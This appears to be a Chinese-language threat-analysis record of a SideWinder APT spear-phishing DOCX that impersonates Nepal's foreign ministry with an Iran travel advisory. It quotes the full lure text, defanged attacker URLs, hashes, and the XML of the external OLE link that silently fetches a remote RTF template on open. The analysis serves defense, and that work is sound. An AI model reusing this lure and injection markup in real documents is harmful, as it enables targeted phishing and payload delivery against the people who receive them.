# [sample] Windows 2026-11 南亚 SideWinder APT 外交诱饵 Travel Advisory-Iran .docx（伪造尼泊尔外交部域名 mofa-gov-np[.]donwloaad-file[.]org 远程模板注入 Fontlayer.rtf 实样）

* **攻击类型**：APT 定向鱼叉式网络钓鱼与零宏文档远程模板注入（仿冒尼泊尔外交部伊朗旅行安全通告 DOCX 诱饵 + 外部 OLE 链接关系 `TargetMode="External"` 静默拉取远程 RTF 模板）
* **活跃时间与地区**：`2026-11-13` 捕获（文档内部 `docProps/core.xml` 元数据记录创建与修改时间为 `2026-09-09T12:05:00Z`，正文仿冒引用 `13 January 2026` 外交部旅行通告） · 南亚地区（针对尼泊尔外交部、驻外使领馆及在伊朗尼泊尔公民相关涉外人员） · 单包实样体积 `16,841` 字节（未披露总体感染量或涉案金额）
* **涉事软件与样本**：
  * **威胁组织**：南亚活跃 APT 组织 `SideWinder`（别名 `Rattlesnake`、`T-APT-04`）
  * **诱饵文件与属性**：`Travel Advisory-Iran .docx`（落盘格式为 OOXML `doc`/DOCX，`16,841` 字节，无任何 VBA 宏；`docProps/core.xml` 记录作者 `Jassi Kapur`、`revision="2"`、`AppVersion="15.0000"`）
  * **伪装机构与正文中嵌入的官方通联信息**：尼泊尔外交部（Ministry of Foreign Affairs, Kathmandu）及尼泊尔驻多哈大使馆（Embassy of Nepal, Doha），正文附有真实风格联络邮箱 `waa@mofa.gov.np`、`informationofficer@mofa.gov.np`、`eondoha@mofa.gov.np` 及电话号码
  * **远程模板外链与仿冒域名**：`hxxps://mofa-gov-np[.]donwloaad-file[.]org/19328/1/38665/2/32/0/0/m/files-608fc3a9/Fontlayer[.]rtf`（子域名冒充尼泊尔外交部官方域名 `mofa.gov.np`，主域采用双写字母拼写仿冒 `donwloaad-file[.]org`，路径内嵌入目标 RTF 文件 `Fontlayer.rtf`）
  * **容器内图文与冗余 XML 组件**：包含 `word/media/deer.jpg`、`word/media/rhino.jpg`（在 `document.xml.rels` 中标注为 `TargetMode="External"`），以及 `comments61.xml`、`captions26.xml`、`numbering180.xml`、`notesSlides125.xml`、`header124.xml`、`legacyDiagram23.xml`、`altChunk53.xml`、`commentsExtended86.xml`、`people99.xml`、`bibliography128.xml`
  * **样本哈希（SHA-256）**：`07213fea47525bfdcd70b5355390c97761cee899929a885a55f8f060b59ffc12`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SideWinder-RemoteTemplate-DOCX_07213fea4752_07213fea47525bfdcd70b5355390c97761cee899929a885a55f8f060b59ffc12.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideWinder-RemoteTemplate-DOCX_07213fea47525bfd.doc`（另存语料库路径：`corpus/samples/unpacked/07213fea47525bfd/07213fea47525bfdcd70b5355390c97761cee899929a885a55f8f060b59ffc12.doc`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（借伊朗局势伪造尼泊尔外交部紧急旅行通告）

* **行为序列与强迫交互**：
  1. 攻击者以伊朗局势紧张为由制作定向鱼叉诱饵文档 `Travel Advisory-Iran .docx`（体积 `16,841` 字节，完全不含 VBA 宏），规避常规邮件网关基于宏特征的拦截策略，面向南亚外交、政务及涉伊朗事务人员投递。
  2. 文档正文（`word/document.xml`）高度仿造尼泊尔外交部（Ministry of Foreign Affairs, Kathmandu）官方旅行安全通告格式与口吻，敦促尼泊尔公民暂缓赴伊并要求在伊人员尽快撤离及备妥护照、身份证件，同时附上加德满都外交部与尼泊尔驻多哈大使馆的真实样式联系电话与官方邮箱，借紧急安全关切诱导收件人立即在 Microsoft Word 中打开查阅全文。
* **真实诱骗原话 / 界面文案**：

> **【文档正文诱饵全文（`word/document.xml` 实测提取英文原文与中文直译）】**
> * `"In light of the unfolding developments in Iran, Nepali citizens are strongly advised to defer any plans to travel to the country until the situation returns to normal. Likewise, Nepali nationals currently residing or working in Iran are advised to leave the country at the earliest possible opportunity through any available means. Nepali citizens in Iran are also requested to make their travel documents including passport and identity cards ready for ease of emergency exit from the country. Please also refer to the Ministry’s Travel Advisory dated 13 January 2026 in this regard. For coordination, you may kindly contact the Ministry of Foreign Affairs, Kathmandu, and the Embassy of Nepal, Doha, through the contact details provided below. Ministry of Foreign Affairs, Kathmandu: Telephone: +977-014200182-85, +977-9862678437 E-mail: waa@mofa.gov.np Telephone: +977-14200480, +977-9851354565 E-mail: informationofficer@mofa.gov.np Embassy of Nepal, Doha: Telephone: +974-6621 4419 E-mail: eondoha@mofa.gov.np"`
>   （鉴于伊朗当前局势发展，强烈建议尼泊尔公民在局势恢复正常前暂缓前往该国的任何计划。同样，建议目前在伊朗居住或工作的尼泊尔公民尽快通过任何可行途径离开该国。亦请身处伊朗的尼泊尔公民备妥护照及身份证件等旅行文件，以便紧急撤离该国。就此事宜亦请查阅外交部 2026 年 1 月 13 日发布的旅行通告。如需协调，请通过以下联系方式联系加德满都尼泊尔外交部及多哈尼泊尔大使馆。加德满都外交部：电话 +977-014200182-85、+977-9862678437，邮箱 waa@mofa.gov.np；电话 +977-14200480、+977-9851354565，邮箱 informationofficer@mofa.gov.np；多哈尼泊尔大使馆：电话 +974-6621 4419，邮箱 eondoha@mofa.gov.np）

#### 阶段 2：打开文档触发零宏外部 OLE 远程模板拉取

* **行为序列与强迫交互**：
  1. 受害者使用 Microsoft Word 打开 `Travel Advisory-Iran .docx` 后，Word 自动解析 `word/document.xml` 中的嵌入式外部链接对象 `<o:OLEObject Type="Link" ProgID="Word.Document.8" r:id="rId987" UpdateMode="Always">`（`<o:LinkType>EnhancedMetaFile</o:LinkType>`）。
  2. 结合关系文件 `word/_rels/document.xml.rels` 中 `rId987` 对应的 `TargetMode="External"` 配置，Word 无需用户启用任何宏或二次确认弹窗，即在后台静默向攻击者控制域 `hxxps://mofa-gov-np[.]donwloaad-file[.]org/19328/1/38665/2/32/0/0/m/files-608fc3a9/Fontlayer[.]rtf` 发起 HTTPS 请求。
  3. 攻击者通过子域名 `mofa-gov-np` 仿冒尼泊尔外交部官方域名 `mofa.gov.np`，主域 `donwloaad-file[.]org` 采用双写字母 typosquatting 混淆视听，并在 URL 路径中嵌入多段数字追踪参数（`/19328/1/38665/2/32/0/0/m/files-608fc3a9/`）以标识受害目标或投递批次。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段弹窗文案（外部 OLE 链接拉取过程在 Word 文档解析阶段后台静默完成）。

#### 阶段 3：远程漏洞文档 `Fontlayer.rtf` 渲染与二阶段载荷植入（同族链路关联）

* **行为序列与强迫交互**：
  1. 当远端服务器返回恶意 RTF 模板文件 `Fontlayer.rtf` 后，Word 自动加载并渲染该远程文档内容，在受影响环境中触发 RTF 漏洞利用并拉取或解密二阶段内存载荷。
  2. 根据同系 `SideWinder` 攻击档案记录，二阶段载荷通常经漏洞利用链（如公式编辑器漏洞）在内存中解码执行并派生脚本或加载后渗透窃密框架，实现对目标主机情报的持续窃取。
  3. **静态实证边界说明**：本次落盘的本地实样 `07213fea...doc` 为纯外层投递容器（内部无任何 PE/DEX/宏可执行代码），远端二阶段文件 `Fontlayer.rtf` 未随外层 DOCX 样本一并落盘，故本档案中与 `Fontlayer.rtf` 后续执行相关的机制说明仅依据文档内实测外链及 `SideWinder` 同族主档案关联。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **OOXML 容器结构与元数据特征（实测 `16,841` 字节，魔数 `50 4B 03 04`）**：
   * ZIP 容器共包含 `23` 个条目，无 `vbaProject.bin` 宏二进制，无内嵌可执行体；文档属性 `docProps/core.xml` 记录创建者与最后修改者为 `Jassi Kapur`，时间戳 `2026-09-09T12:05:00Z`，修订版本 `2`。
   * 容器内携带伪装图像 `word/media/deer.jpg`、`word/media/rhino.jpg`，以及大量结构混淆或占位 XML 部件（`comments61.xml`、`captions26.xml`、`numbering180.xml`、`notesSlides125.xml`、`header124.xml`、`legacyDiagram23.xml`、`altChunk53.xml`、`commentsExtended86.xml`、`people99.xml`、`bibliography128.xml`），在 `document.xml.rels` 中被重复映射为多个 `header` 类型关系项（`rid218`、`rid289`、`rid272`、`rid39`、`rid85`、`rid535`、`rid493`、`rid604`、`rid558`、`rid423`）。
2. **`word/_rels/document.xml.rels` 外部恶意模板链接实证片段**：
   ```xml
   <Relationship Id="rId987"
     Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject"
     Target="hxxps://mofa-gov-np[.]donwloaad-file[.]org/19328/1/38665/2/32/0/0/m/files-608fc3a9/Fontlayer[.]rtf"
     TargetMode="External"/>
   <Relationship Id="rId102"
     Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image"
     Target="media/deer.jpg" TargetMode="External"/>
   <Relationship Id="rId103"
     Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image"
     Target="media/rhino.jpg" TargetMode="External"/>
   ```
3. **`word/document.xml` 外部 OLE 对象自动更新触发锚点**：
   ```xml
   <o:OLEObject Type="Link" ProgID="Word.Document.8" ShapeID="_x0000_i1025"
                DrawAspect="Content" r:id="rId987" UpdateMode="Always">
     <o:LinkType>EnhancedMetaFile</o:LinkType>
     <o:LockedField>false</o:LockedField>
     <o:FieldCodes>\f 0</o:FieldCodes>
   </o:OLEObject>
   ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无独立外部网页报告（本档案依据本地捕获实样静态逆向与主事件档案 [SideWinder 南亚海事国防与核能DOCX远程模板注入RTF漏洞链](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/wiki/[APT攻击]%20APT%20Campaigns/[APT]%20SideWinder%20南亚海事国防与核能DOCX远程模板注入RTF漏洞链.md) 整理）。
* **真实下载样本**（来源池：MalwareBazaar）：
  * `SideWinder-RemoteTemplate-DOCX`（`Travel Advisory-Iran .docx`）| SHA-256：[`07213fea47525bfdcd70b5355390c97761cee899929a885a55f8f060b59ffc12`](https://bazaar.abuse.ch/sample/07213fea47525bfdcd70b5355390c97761cee899929a885a55f8f060b59ffc12/) | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/SideWinder-RemoteTemplate-DOCX_07213fea4752_07213fea47525bfdcd70b5355390c97761cee899929a885a55f8f060b59ffc12.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/SideWinder-RemoteTemplate-DOCX_07213fea47525bfd.doc`
